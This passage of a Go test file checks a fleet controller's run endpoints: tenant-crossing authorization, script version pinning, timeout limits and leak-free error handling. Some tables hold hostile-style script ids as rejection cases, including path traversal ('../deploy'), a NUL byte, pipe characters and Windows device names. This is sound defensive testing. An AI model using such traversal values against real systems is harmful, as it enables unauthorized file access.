	fleet.FleetQuery
	searches atomic.Int32
}

func (q *countingFleetQuery) Search(ctx context.Context, f fleet.Filter) ([]fleet.StewardResult, error) {
	q.searches.Add(1)
	return q.FleetQuery.Search(ctx, f)
}

// setupCrossingRunServer is a run server over the real fleet.MemoryQuery with a
// tenant-crossing store and a client tenant ("msp-run", beneath the seeded root)
// for ADR-025 boundary tests.
func setupCrossingRunServer(t *testing.T, stewards []fleet.StewardData) (*Server, *controllerrun.Manager, *countingFleetQuery) {
	t.Helper()
	server, manager, _ := setupRunServer(t, nil)
	counting := &countingFleetQuery{FleetQuery: fleet.NewMemoryQuery(fixedStewardProvider(stewards))}
	server.fleetQuery = counting
	wireCrossingStore(t, server)
	_, err := server.tenantManager.CreateTenant(context.Background(), &tenant.TenantRequest{ID: "msp-run", ParentID: testRootTenantID})
	require.NoError(t, err)
	return server, manager, counting
}

// assertNoRunCreated proves a refused run left nothing behind.
func assertNoRunCreated(t *testing.T, manager *controllerrun.Manager) {
	t.Helper()
	runs, err := manager.ListRuns(context.Background(), "", 100, 0)
	require.NoError(t, err)
	assert.Empty(t, runs, "a refused run must create no run record or jobs")
}

func grantRunCrossing(t *testing.T, server *Server, principalID, tenantID string) {
	t.Helper()
	now := time.Now()
	require.NoError(t, server.tenantCrossingStore.CreateTenantCrossing(context.Background(), &business.TenantCrossing{
		ID: "grant-" + principalID, TenantID: tenantID,
		Kind: business.TenantCrossingKindGrant, GrantedBy: "msp-admin",
		CreatedAt: now, ExpiresAt: now.Add(time.Hour),
	}))
}

func signedCommandBody(t *testing.T, server *Server, principalID, target string, targets []string) map[string]interface{} {
	t.Helper()
	return withEnvelopeFields(map[string]interface{}{
		"target":  target,
		"content": base64.StdEncoding.EncodeToString([]byte("hostname")),
		"shell":   "pwsh",
	}, signedOperatorEnvelopeFields(t, server, principalID, []byte("hostname"), "pwsh", targets))
}

func runScriptBody(target string) map[string]interface{} {
	return map[string]interface{}{"target": target, "script_id": "scripts/check.sh", "script_version": "1.0.0"}
}

// boundRootScopedPrincipal is rootScopedPrincipal resolved from an account (as a session or a
// bound certificate would be), so it can sign an operator payload. Its GlobalScope is true, so
// it stays subject to the ADR-025 boundary exactly as the unbound form is.
func boundRootScopedPrincipal(id string) *Principal {
	p := rootScopedPrincipal(id)
	p.AccountBound = true
	return p
}

var (
	runStewardRoot = fleet.StewardData{ID: "steward-root", TenantID: testRootTenantID}
	runStewardMSP  = fleet.StewardData{ID: "steward-msp", TenantID: "msp-run"}
)

// TestRunCommand_RootScopedWithoutCrossing_Challenged guards the ADR-025 boundary on
// ad-hoc runs: a root-scoped principal dispatching to a steward in a client tenant
// without an active crossing gets the crossing challenge, exactly as config push
// does, and no run is created.
func TestRunCommand_RootScopedWithoutCrossing_Challenged(t *testing.T) {
	server, manager, _ := setupCrossingRunServer(t, []fleet.StewardData{runStewardMSP})
	rec := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command",
		boundRootScopedPrincipal("root-operator-run"), signedCommandBody(t, server, "root-operator-run", "id:steward-msp", []string{"steward-msp"}))

	require.Equal(t, http.StatusUnauthorized, rec.Code, rec.Body.String())
	assert.Contains(t, rec.Header().Get("WWW-Authenticate"), `required="tenant-crossing"`)
	assertNoRunCreated(t, manager)
}

// TestRunCommand_RootScopedSelector_Challenged: a fleet selector for /runs/command
// reaching an uncrossed client tenant is refused whole.
func TestRunCommand_RootScopedSelector_Challenged(t *testing.T) {
	server, manager, _ := setupCrossingRunServer(t, []fleet.StewardData{runStewardRoot, runStewardMSP})
	rec := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command",
		boundRootScopedPrincipal("root-operator-run"), signedCommandBody(t, server, "root-operator-run", "all", []string{"steward-root", "steward-msp"}))

	require.Equal(t, http.StatusUnauthorized, rec.Code, rec.Body.String())
	assertNoRunCreated(t, manager)
}

// TestRunCommand_RootScopedWithCrossing_Allowed: with an active crossing on the
// steward's tenant the run is dispatched to exactly the authorized steward, and the
// targets are resolved once.
func TestRunCommand_RootScopedWithCrossing_Allowed(t *testing.T) {
	server, manager, counting := setupCrossingRunServer(t, []fleet.StewardData{runStewardMSP})
	caller := boundRootScopedPrincipal("root-operator-run")
	grantRunCrossing(t, server, caller.ID, "msp-run")

	rec := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command",
		caller, signedCommandBody(t, server, caller.ID, "id:steward-msp", []string{"steward-msp"}))

	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	assert.Equal(t, int32(1), counting.searches.Load(), "the authorized target list is the dispatched list: one fleet search")
	runs, err := manager.ListRuns(context.Background(), "", 100, 0)
	require.NoError(t, err)
	require.Len(t, runs, 1)
	jobs, err := manager.ListRunJobs(context.Background(), runs[0].RunID)
	require.NoError(t, err)
	require.Len(t, jobs, 1)
	assert.Equal(t, "steward-msp", jobs[0].DeviceID)
}

// TestRunScript_RootScopedExplicitID_Challenged: an explicit id: target for
// /runs/script in an uncrossed client tenant is challenged; nothing is created.
func TestRunScript_RootScopedExplicitID_Challenged(t *testing.T) {
	server, manager, _ := setupCrossingRunServer(t, []fleet.StewardData{runStewardRoot, runStewardMSP})
	rec := postRunWithPrincipal(t, server.handlePostRunScript, "/api/v1/runs/script",
		rootScopedPrincipal("root-operator-run"), runScriptBody("id:steward-msp"))

	require.Equal(t, http.StatusUnauthorized, rec.Code, rec.Body.String())
	assertNoRunCreated(t, manager)
}

// TestRunScript_RootScopedSelectorSpanningTenants_RefusedWhole: a fleet selector
// reaching the root tenant and an uncrossed client tenant is refused as a whole,
// never silently narrowed to the tenants the caller may reach.
func TestRunScript_RootScopedSelectorSpanningTenants_RefusedWhole(t *testing.T) {
	server, manager, _ := setupCrossingRunServer(t, []fleet.StewardData{runStewardRoot, runStewardMSP})
	rec := postRunWithPrincipal(t, server.handlePostRunScript, "/api/v1/runs/script",
		rootScopedPrincipal("root-operator-run"), runScriptBody("all"))

	require.Equal(t, http.StatusUnauthorized, rec.Code, rec.Body.String())
	assertNoRunCreated(t, manager)
}

// TestRunScript_RootScopedRootTenantOnly_PassesCrossingThenNeedsTenant: a root-scoped
// principal acting on stewards in the root tenant itself needs no crossing; it has no
// caller tenant, so a library run is refused with TENANT_REQUIRED and creates nothing.
func TestRunScript_RootScopedRootTenantOnly_PassesCrossingThenNeedsTenant(t *testing.T) {
	server, manager, _ := setupCrossingRunServer(t, []fleet.StewardData{runStewardRoot})
	rec := postRunWithPrincipal(t, server.handlePostRunScript, "/api/v1/runs/script",
		rootScopedPrincipal("root-operator-run"), runScriptBody("all"))

	require.Equal(t, http.StatusBadRequest, rec.Code, rec.Body.String())
	assert.Equal(t, "TENANT_REQUIRED", codeOf(t, rec))
	assertNoRunCreated(t, manager)
}

// TestRunScript_RootScopedZeroMatches_PassesCrossingThenNeedsTenant: a selector matching
// no stewards reaches no tenant, so the crossing refuses nothing; the caller has no
// tenant, so the library run is refused with TENANT_REQUIRED and creates nothing.
func TestRunScript_RootScopedZeroMatches_PassesCrossingThenNeedsTenant(t *testing.T) {
	server, manager, _ := setupCrossingRunServer(t, nil)
	rec := postRunWithPrincipal(t, server.handlePostRunScript, "/api/v1/runs/script",
		rootScopedPrincipal("root-operator-run"), runScriptBody("all"))

	require.Equal(t, http.StatusBadRequest, rec.Code, rec.Body.String())
	assert.Equal(t, "TENANT_REQUIRED", codeOf(t, rec))
	assertNoRunCreated(t, manager)
}

// TestRunScript_RootScopedEmptyTenantSteward_Denied: a matched steward with no
// tenant is denied rather than treated as the root tenant.
func TestRunScript_RootScopedEmptyTenantSteward_Denied(t *testing.T) {
	server, manager, _ := setupCrossingRunServer(t, []fleet.StewardData{{ID: "steward-orphan"}})
	rec := postRunWithPrincipal(t, server.handlePostRunScript, "/api/v1/runs/script",
		rootScopedPrincipal("root-operator-run"), runScriptBody("all"))

	assert.Equal(t, http.StatusNotFound, rec.Code, rec.Body.String())
	assertNoRunCreated(t, manager)
}

// TestRunScript_RootScopedAmbiguousRoot_Denied: with two top-level tenants the
// root is ambiguous, so root-scoped dispatch to either is denied.
func TestRunScript_RootScopedAmbiguousRoot_Denied(t *testing.T) {
	server, manager, _ := setupCrossingRunServer(t, []fleet.StewardData{{ID: "steward-legacy", TenantID: "legacy-top"}})
	seedLegacyTopLevelTenant(t, server, "legacy-top")
	rec := postRunWithPrincipal(t, server.handlePostRunScript, "/api/v1/runs/script",
		rootScopedPrincipal("root-operator-run"), runScriptBody("all"))

	assert.Equal(t, http.StatusNotFound, rec.Code, rec.Body.String())
	assertNoRunCreated(t, manager)
}

// TestRunScript_FleetSearchError_ServiceUnavailable: a failed target resolution
// refuses the run with 503 and creates nothing.
func TestRunScript_FleetSearchError_ServiceUnavailable(t *testing.T) {
	server, manager, _ := setupCrossingRunServer(t, nil)
	server.fleetQuery = &failingFleetQuery{}
	rec := postRunWithPrincipal(t, server.handlePostRunScript, "/api/v1/runs/script",
		rootScopedPrincipal("root-operator-run"), runScriptBody("all"))

	assert.Equal(t, http.StatusServiceUnavailable, rec.Code, rec.Body.String())
	assertNoRunCreated(t, manager)
}

// TestPostRunCommand_Timeout covers the per-run execution timeout (Issue #5393): a
// value outside 1s-60m is a 400 stating the range, an in-range value reaches
// QueuedExecution.Timeout, and an absent value gets the 5m default.
func TestPostRunCommand_Timeout(t *testing.T) {
	const content = "hostname"
	stewards := []fleet.StewardResult{{ID: "steward-1", TenantID: "test-tenant"}}
	principal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")

	post := func(t *testing.T, timeout interface{}) (*httptest.ResponseRecorder, *scriptmodule.ExecutionQueue) {
		server, _, queue := setupRunServer(t, stewards)
		body := withEnvelopeFields(map[string]interface{}{
			"target":  "id:steward-1",
			"content": base64.StdEncoding.EncodeToString([]byte(content)),
			"shell":   "bash",
		}, signedOperatorEnvelopeFields(t, server, principal.ID, []byte(content), "bash", []string{"steward-1"}))
		if timeout != nil {
			body["timeout_seconds"] = timeout
		}
		return postRunCommand(t, server, principal, body), queue
	}

	for _, secs := range []int{0, -5, 3601, 86400} {
		rec, queue := post(t, secs)
		require.Equal(t, http.StatusBadRequest, rec.Code, "timeout_seconds=%d body: %s", secs, rec.Body.String())
		assert.Contains(t, rec.Body.String(), "between 1s and 60m")
		assert.Empty(t, queue.PeekForDevice("steward-1"), "rejected timeout must not queue")
	}

	for secs, want := range map[int]time.Duration{1: time.Second, 170: 170 * time.Second, 3600: time.Hour} {
		rec, queue := post(t, secs)
		require.Equal(t, http.StatusOK, rec.Code, "timeout_seconds=%d body: %s", secs, rec.Body.String())
		queued := queue.PeekForDevice("steward-1")
		require.Len(t, queued, 1)
		assert.Equal(t, want, queued[0].Timeout)
	}

	rec, queue := post(t, nil)
	require.Equal(t, http.StatusOK, rec.Code, "body: %s", rec.Body.String())
	queued := queue.PeekForDevice("steward-1")
	require.Len(t, queued, 1)
	assert.Equal(t, 5*time.Minute, queued[0].Timeout, "absent timeout gets the 5m default")
}

// ---- pinned library script runs ---------------------------------------------

const pinTenant = "test-tenant"

func pinStewards() []fleet.StewardResult {
	return []fleet.StewardResult{{ID: "steward-pin", TenantID: pinTenant}}
}

func pinCaller() *Principal {
	return runPrincipal("pin-caller", []string{"steward:execute-scripts"}, pinTenant)
}

func runIDOf(t *testing.T, rec *httptest.ResponseRecorder) string {
	t.Helper()
	require.Equal(t, http.StatusOK, rec.Code, rec.Body.String())
	var resp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	runID, _ := resp.Data.(map[string]interface{})["run_id"].(string)
	require.NotEmpty(t, runID)
	return runID
}

// deliverRunScript dequeues the device's one execution and prepares it the way the
// dispatcher does, with an empty tenant.
func deliverRunScript(t *testing.T, queue *scriptmodule.ExecutionQueue, deviceID string) *scriptmodule.PreparedExecution {
	t.Helper()
	execs, err := queue.DequeueForDevice(deviceID)
	require.NoError(t, err)
	require.Len(t, execs, 1)
	prepared, err := queue.PrepareExecutionForDevice(context.Background(), deviceID, "", execs[0])
	require.NoError(t, err)
	return prepared
}

func assertQueueEmpty(t *testing.T, queue *scriptmodule.ExecutionQueue, deviceID string) {
	t.Helper()
	assert.Empty(t, queue.PeekForDevice(deviceID), "a refused run must queue nothing")
}

func TestPostRunScript_NamedVersionDeliveredAfterHigherPublish(t *testing.T) {
	server, _, queue := setupRunServer(t, pinStewards())
	v1 := storeRunScript(t, server, pinTenant, "deploy", "1.0.0", "echo one\n")
	storeRunScript(t, server, pinTenant, "deploy", "1.1.0", "echo two\n")

	runID := runIDOf(t, postRunScript(t, server, pinCaller(), map[string]interface{}{
		"target": "id:steward-pin", "script_id": "deploy", "script_version": "1.0.0",
	}))
	storeRunScript(t, server, pinTenant, "deploy", "1.2.0", "echo three\n")

	prepared := deliverRunScript(t, queue, "steward-pin")
	assert.Equal(t, "1.0.0", prepared.ScriptVersion)
	assert.Equal(t, "echo one\n", prepared.ScriptContent)

	run := dataOf[map[string]interface{}](t, getRun(t, server, NewTestKey(t, server, []string{"steward:read-scripts"}), runID))
	assert.Equal(t, "1.0.0", run["script_version"])
	assert.Equal(t, v1.Hash, run["script_hash"])
	assert.Equal(t, "1.0.0", run["script_version_requested"])
}

func TestPostRunScript_UnresolvableScriptCreatesNothing(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	storeRunScript(t, server, pinTenant, "deploy", "1.0.0", "echo one\n")

	for name, body := range map[string]map[string]interface{}{
		"unknown script":  {"target": "id:steward-pin", "script_id": "nope", "script_version": "1.0.0"},
		"unknown version": {"target": "id:steward-pin", "script_id": "deploy", "script_version": "9.9.9"},
	} {
		t.Run(name, func(t *testing.T) {
			rec := postRunScript(t, server, pinCaller(), body)
			assert.Equal(t, http.StatusNotFound, rec.Code, rec.Body.String())
			assert.Equal(t, "SCRIPT_NOT_FOUND", codeOf(t, rec))
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
	}
}

func TestPostRunScript_NoLibraryWired_ServiceUnavailable(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	server.SetScriptRepository(nil)

	rec := postRunScript(t, server, pinCaller(), map[string]interface{}{"target": "id:steward-pin", "script_id": "deploy", "script_version": "1.0.0"})
	assert.Equal(t, http.StatusServiceUnavailable, rec.Code, rec.Body.String())
	assert.Equal(t, "SERVICE_UNAVAILABLE", codeOf(t, rec))
	assertNoRunCreated(t, manager)
	assertQueueEmpty(t, queue, "steward-pin")
}

// TestPostRunScript_LibraryReadFails_ServiceUnavailable: a store that cannot be read
// is not a missing script. The route answers 503 without the store's error text and
// creates nothing.
func TestPostRunScript_LibraryReadFails_ServiceUnavailable(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	library, err := scriptmodule.NewTenantScriptRepository(namespaceFailStore{
		ConfigStore: pkgtesting.SetupTestStorage(t).GetConfigStore(),
		namespace:   "scripts",
	})
	require.NoError(t, err)
	server.SetScriptRepository(library)

	_, err = library.GetForTenant(pinTenant, "deploy", "")
	require.ErrorContains(t, err, "backend unavailable")
	assert.NotErrorIs(t, err, scriptmodule.ErrScriptNotFound)
	assert.NotErrorIs(t, err, cfgconfig.ErrConfigNotFound)

	for name, body := range map[string]map[string]interface{}{
		"named version": {"target": "id:steward-pin", "script_id": "deploy", "script_version": "1.0.0"},
	} {
		t.Run(name, func(t *testing.T) {
			rec := postRunScript(t, server, pinCaller(), body)
			require.Equal(t, http.StatusServiceUnavailable, rec.Code, rec.Body.String())
			var resp ErrorResponse
			require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
			require.NotNil(t, resp.Error)
			assert.Equal(t, "SERVICE_UNAVAILABLE", resp.Error.Code)
			assert.Equal(t, "Script library not available", resp.Error.Message)
			for _, leaked := range []string{"backend unavailable", "failed to read script", pinTenant} {
				assert.NotContains(t, rec.Body.String(), leaked)
			}
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
	}
}

// TestPostRunScript_IDStoreCannotNameIsNotFoundWithoutRead: a script id that holds a
// character a Windows file name cannot hold, or that is a reserved device name, cannot
// name a stored script in any config store, on any OS. Over a library whose every
// read fails, the route answers 404 SCRIPT_NOT_FOUND, so the store was never asked,
// and creates nothing.
func TestPostRunScript_IDStoreCannotNameIsNotFoundWithoutRead(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	library, err := scriptmodule.NewTenantScriptRepository(namespaceFailStore{
		ConfigStore: pkgtesting.SetupTestStorage(t).GetConfigStore(),
		namespace:   "scripts",
	})
	require.NoError(t, err)
	server.SetScriptRepository(library)

	for name, body := range map[string]map[string]interface{}{
		"id with ?":        {"target": "id:steward-pin", "script_id": "a?b", "script_version": "1.0.0"},
		"id device name":   {"target": "id:steward-pin", "script_id": "CON", "script_version": "1.0.0"},
		"id device ext":    {"target": "id:steward-pin", "script_id": "lpt9.log", "script_version": "1.0.0"},
		"id with colon":    {"target": "id:steward-pin", "script_id": "deploy:v1", "script_version": "1.0.0"},
		"id with pipe":     {"target": "id:steward-pin", "script_id": "a|b", "script_version": "1.0.0"},
		"id with quote":    {"target": "id:steward-pin", "script_id": `a"b`, "script_version": "1.0.0"},
		"id with brackets": {"target": "id:steward-pin", "script_id": "<a>", "script_version": "1.0.0"},
		"id with star":     {"target": "id:steward-pin", "script_id": "a*", "script_version": "1.0.0"},
	} {
		t.Run(name, func(t *testing.T) {
			rec := postRunScript(t, server, pinCaller(), body)
			require.Equal(t, http.StatusNotFound, rec.Code, rec.Body.String())
			assert.Equal(t, "SCRIPT_NOT_FOUND", codeOf(t, rec))
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
	}
}

// TestPostRunScript_VersionStoreCannotNameIsInvalidWithoutRead: a script_version that
// holds a character a Windows file name cannot hold is not one exact version, so the
// request decoder refuses it with 400 INVALID_SCRIPT_VERSION before the key-segment
// check is reached. Over a library whose every read fails, the 400 shows the store was
// never asked, and nothing is created.
func TestPostRunScript_VersionStoreCannotNameIsInvalidWithoutRead(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	library, err := scriptmodule.NewTenantScriptRepository(namespaceFailStore{
		ConfigStore: pkgtesting.SetupTestStorage(t).GetConfigStore(),
		namespace:   "scripts",
	})
	require.NoError(t, err)
	server.SetScriptRepository(library)

	rec := postRunScript(t, server, pinCaller(), map[string]interface{}{
		"target": "id:steward-pin", "script_id": "deploy", "script_version": "1.0:0",
	})
	require.Equal(t, http.StatusBadRequest, rec.Code, rec.Body.String())
	assert.Equal(t, "INVALID_SCRIPT_VERSION", codeOf(t, rec))
	assertNoRunCreated(t, manager)
	assertQueueEmpty(t, queue, "steward-pin")
}

func TestPostRunScript_ParametersResolveByPinnedVersionSchema(t *testing.T) {
	server, _, queue := setupRunServer(t, pinStewards())
	storeRunScript(t, server, pinTenant, "deploy", "1.0.0", "echo one\n", scriptmodule.ScriptParameter{Name: "p", Type: "string", Default: "from-1.0.0"})
	storeRunScript(t, server, pinTenant, "deploy", "1.1.0", "echo two\n", scriptmodule.ScriptParameter{Name: "p", Type: "string", Default: "from-1.1.0"})

	runIDOf(t, postRunScript(t, server, pinCaller(), map[string]interface{}{
		"target": "id:steward-pin", "script_id": "deploy", "script_version": "1.0.0",
	}))

	queued := queue.PeekForDevice("steward-pin")
	require.Len(t, queued, 1)
	assert.Equal(t, map[string]string{"p": "from-1.0.0"}, queued[0].Parameters)
}

// The relay scope of a direct run is the effective permission list of the exact
// version it pins: a list set on 1.0.0 reaches a run of 1.0.0 and does not leak to a
// run of 2.0.0, a received version (no list) gets no relay scope, and the operator
// run of a version with a list still prepares under the automation queue guards.
func TestPostRunScript_RelayScopeIsThePinnedVersionList(t *testing.T) {
	server, _, queue := setupRunServer(t, pinStewards())
	cs := pkgtesting.SetupTestStorage(t).GetConfigStore()
	server.SetPrivilegeStore(cs)
	_, err := server.tenantManager.CreateTenant(context.Background(), &tenant.TenantRequest{ID: pinTenant, ParentID: testRootTenantID})
	require.NoError(t, err)
	v1 := storeRunScript(t, server, pinTenant, "deploy", "1.0.0", "echo one\n")
	storeRunScript(t, server, pinTenant, "deploy", "2.0.0", "echo two\n")
	setScriptPerms(t, cs, pinTenant, v1, "steward:read-scripts")
	server.registerAutomationQueueGuards()

	runIDOf(t, postRunScript(t, server, pinCaller(), map[string]interface{}{"target": "id:steward-pin", "script_id": "deploy", "script_version": "1.0.0"}))
	queued := queue.PeekForDevice("steward-pin")
	require.Len(t, queued, 1)
	first := queued[0].ExecutionID
	assert.Equal(t, []string{"steward:read-scripts"}, queued[0].Metadata["required_api_scope"])
	assert.Equal(t, "pin-caller", queued[0].Metadata[scriptmodule.MetaOperatorPrincipal])
	prepared := deliverRunScript(t, queue, "steward-pin")
	assert.Equal(t, "echo one\n", prepared.ScriptContent)

	runIDOf(t, postRunScript(t, server, pinCaller(), map[string]interface{}{"target": "id:steward-pin", "script_id": "deploy", "script_version": "2.0.0"}))
	var second *scriptmodule.QueuedExecution
	for _, qe := range queue.PeekForDevice("steward-pin") {
		if qe.ExecutionID != first {
			second = qe
		}
	}
	require.NotNil(t, second)
	_, hasScope := second.Metadata["required_api_scope"]
	assert.False(t, hasScope, "a received version's run carries no relay scope; 1.0.0's list does not leak")
}

// A permission list that cannot be read refuses the run; nothing is queued.
func TestPostRunScript_PermissionListReadFailureRefused(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	cs := pkgtesting.SetupTestStorage(t).GetConfigStore()
	server.SetPrivilegeStore(namespaceFailStore{ConfigStore: cs, namespace: "content-permissions-script"})
	_, err := server.tenantManager.CreateTenant(context.Background(), &tenant.TenantRequest{ID: pinTenant, ParentID: testRootTenantID})
	require.NoError(t, err)
	storeRunScript(t, server, pinTenant, "deploy", "1.0.0", "echo one\n")

	rec := postRunScript(t, server, pinCaller(), map[string]interface{}{"target": "id:steward-pin", "script_id": "deploy", "script_version": "1.0.0"})
	require.Equal(t, http.StatusServiceUnavailable, rec.Code, rec.Body.String())
	assertNoRunCreated(t, manager)
	assert.Zero(t, queue.GetTotalQueueDepth())
}

// damageStoredRunScript rewrites one stored library object through the real config
// store behind the library so that it no longer reads back: replace is applied to
// the stored bytes (a content edit that fails the integrity check, or a break that
// fails the parse).
func damageStoredRunScript(t *testing.T, store cfgconfig.ConfigStore, tenantID, id, version string, damage func([]byte) []byte) {
	t.Helper()
	key := &cfgconfig.ConfigKey{TenantID: tenantID, Namespace: "scripts", Name: id, Scope: version}
	entry, err := store.GetConfig(context.Background(), key)
	require.NoError(t, err)
	entry.Data = damage(entry.Data)
	require.NoError(t, store.StoreConfig(context.Background(), entry))
}

// TestPostRunScript_StoredRecordOfAnotherVersionIsNotRun: the library answers the
// named key with a record whose own version is another one (a record filed under the
// wrong key, or a case-insensitive file system folding "1.0.0-RC1" onto
// "1.0.0-rc1"). Its content and hash are intact, so only the version check catches
// it: the route answers 404 SCRIPT_NOT_FOUND and creates nothing, so a run never
// executes a version the operator did not name.
func TestPostRunScript_StoredRecordOfAnotherVersionIsNotRun(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	store := pkgtesting.SetupTestStorage(t).GetConfigStore()
	library, err := scriptmodule.NewTenantScriptRepository(store)
	require.NoError(t, err)
	server.SetScriptRepository(library)

	storeRunScript(t, server, pinTenant, "deploy", "1.0.0", "echo one\n")
	storeRunScript(t, server, pinTenant, "deploy", "1.1.0", "echo two\n")
	newer, err := store.GetConfig(context.Background(), &cfgconfig.ConfigKey{TenantID: pinTenant, Namespace: "scripts", Name: "deploy", Scope: "1.1.0"})
	require.NoError(t, err)
	damageStoredRunScript(t, store, pinTenant, "deploy", "1.0.0", func([]byte) []byte { return newer.Data })

	rec := postRunScript(t, server, pinCaller(), map[string]interface{}{
		"target": "id:steward-pin", "script_id": "deploy", "script_version": "1.0.0",
	})
	assert.Equal(t, http.StatusNotFound, rec.Code, rec.Body.String())
	assert.Equal(t, "SCRIPT_NOT_FOUND", codeOf(t, rec))
	assertNoRunCreated(t, manager)
	assertQueueEmpty(t, queue, "steward-pin")
}

// TestPostRunScript_DamagedRecordIs503_MissingIs404: a script or version that does
// not exist, and an id or version that cannot name a stored object, is a 404; a
// stored record that does not parse or fails its integrity check is the library's
// 503 with a generic message that carries no stored content, tenant or error text,
// never a server error. Every refusal creates nothing.
func TestPostRunScript_DamagedRecordIs503_MissingIs404(t *testing.T) {
	server, manager, queue := setupRunServer(t, pinStewards())
	store := pkgtesting.SetupTestStorage(t).GetConfigStore()
	library, err := scriptmodule.NewTenantScriptRepository(store)
	require.NoError(t, err)
	server.SetScriptRepository(library)

	storeRunScript(t, server, pinTenant, "deploy", "1.0.0", "echo ok\n")
	storeRunScript(t, server, pinTenant, "parse-broken", "1.0.0", "echo SECRET-PARSE-BODY\n")
	storeRunScript(t, server, pinTenant, "hash-broken", "1.0.0", "echo SECRET-HASH-BODY\n")
	// The latest pointer and the version entry are separate stored objects.
	for _, scope := range []string{"latest", "1.0.0"} {
		damageStoredRunScript(t, store, pinTenant, "parse-broken", scope, func([]byte) []byte {
			return []byte("DAMAGED-PARSE-MARKER: [unterminated\n  - {")
		})
		damageStoredRunScript(t, store, pinTenant, "hash-broken", scope, func(b []byte) []byte {
			return bytes.Replace(b, []byte("SECRET-HASH-BODY"), []byte("DAMAGED-HASH-MARKER"), 1)
		})
	}

	missing := map[string]map[string]interface{}{
		"unknown script":  {"script_id": "nope", "script_version": "1.0.0"},
		"unknown version": {"script_id": "deploy", "script_version": "9.9.9"},
	}
	unnameable := map[string]map[string]interface{}{
		"id with slash":     {"script_id": "a/b", "script_version": "1.0.0"},
		"id with backslash": {"script_id": `a\b`, "script_version": "1.0.0"},
		"id dot dot":        {"script_id": "..", "script_version": "1.0.0"},
		"id traversal":      {"script_id": "../deploy", "script_version": "1.0.0"},
		"id leading dot":    {"script_id": ".hidden", "script_version": "1.0.0"},
		"id trailing dot":   {"script_id": "deploy.", "script_version": "1.0.0"},
		"id padded":         {"script_id": " deploy", "script_version": "1.0.0"},
		"id with NUL":       {"script_id": "de\x00ploy", "script_version": "1.0.0"},
		"id absolute":       {"script_id": "/opt/scripts/check", "script_version": "1.0.0"},
		"id with ?":         {"script_id": "a?b", "script_version": "1.0.0"},
		"id device name":    {"script_id": "con.txt", "script_version": "1.0.0"},
	}
	for name, body := range merged(missing, unnameable) {
		t.Run("404 "+name, func(t *testing.T) {
			body["target"] = "id:steward-pin"
			rec := postRunScript(t, server, pinCaller(), body)
			assert.Equal(t, http.StatusNotFound, rec.Code, rec.Body.String())
			assert.Equal(t, "SCRIPT_NOT_FOUND", codeOf(t, rec))
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
	}

	for name, body := range map[string]map[string]interface{}{
		"stored version fails integrity": {"script_id": "hash-broken", "script_version": "1.0.0"},
		"named version does not parse":   {"script_id": "parse-broken", "script_version": "1.0.0"},
	} {
		t.Run("503 "+name, func(t *testing.T) {
			body["target"] = "id:steward-pin"
			rec := postRunScript(t, server, pinCaller(), body)
			require.Equal(t, http.StatusServiceUnavailable, rec.Code, rec.Body.String())
			assert.Equal(t, "SERVICE_UNAVAILABLE", codeOf(t, rec))
			var resp ErrorResponse
			require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
			require.NotNil(t, resp.Error)
			assert.Equal(t, "Script library not available", resp.Error.Message)
			for _, leaked := range []string{"DAMAGED", "SECRET", pinTenant, "integrity", "hash", "parse", "yaml", "scripts/", "unterminated"} {
				assert.NotContains(t, rec.Body.String(), leaked)
			}
			assertNoRunCreated(t, manager)
			assertQueueEmpty(t, queue, "steward-pin")
		})
	}
	for _, id := range []string{"parse-broken", "hash-broken"} {
		assertRunScriptWithoutVersionRefused(t, server, manager, queue, id)
	}
}

// stripStoredRunScriptField returns a damage function for damageStoredRunScript that
// removes one field from a stored library record and marshals it again: "metadata"
// drops the whole metadata block, "metadata.version" only its version. Content and
// hash are kept, so the record still parses and passes its integrity check.
func stripStoredRunScriptField(t *testing.T, field string) func([]byte) []byte {
	return func(data []byte) []byte {
		t.Helper()
		var record map[string]interface{}
		require.NoError(t, yaml.Unmarshal(data, &record))
		require.Contains(t, record, "content")
		require.Contains(t, record, "hash")
		switch field {
		case "metadata":
			require.Contains(t, record, "metadata")
			delete(record, "metadata")
		case "metadata.version":
			metadata, ok := record["metadata"].(map[string]interface{})
			require.True(t, ok, "stored record has no metadata map")
			require.Contains(t, metadata, "version")
			delete(metadata, "version")
		default:
			t.Fatalf("unknown field %q", field)
		}
		out, err := yaml.Marshal(record)
		require.NoError(t, err)
		return out
	}
}

// assertRunScriptWithoutVersionRefused posts a run of script id that names no
// script_version. Since epic 6857 the route requires the exact version, so the
// request is refused with 400 MISSING_SCRIPT_VERSION before the library is read,
// whatever the stored "latest" object holds, and nothing is created.
func assertRunScriptWithoutVersionRefused(t *testing.T, server *Server, manager *controllerrun.Manager, queue *scriptmodule.ExecutionQueue, id string) {
	t.Helper()
	t.Run("400 "+id+" without script_version", func(t *testing.T) {
		rec := postRunScript(t, server, pinCaller(), map[string]interface{}{
			"target": "id:steward-pin", "script_id": id,
		})
		require.Equal(t, http.StatusBadRequest, rec.Code, rec.Body.String())
		assert.Equal(t, "MISSING_SCRIPT_VERSION", codeOf(t, rec))
		assertNoRunCreated(t, manager)
		assertQueueEmpty(t, queue, "steward-pin")
	})
}

// TestPostRunScript_IncompleteRecordIs404: a stored record that parses and passes
// its integrity check but reads back with no metadata, or with metadata that has no
// version, names no version the run could be pinned to: the route answers 404
// SCRIPT_NOT_FOUND, never a server error, and creates no run and queues nothing.
// Both stored objects (the "latest" pointer and the version entry) are stripped.
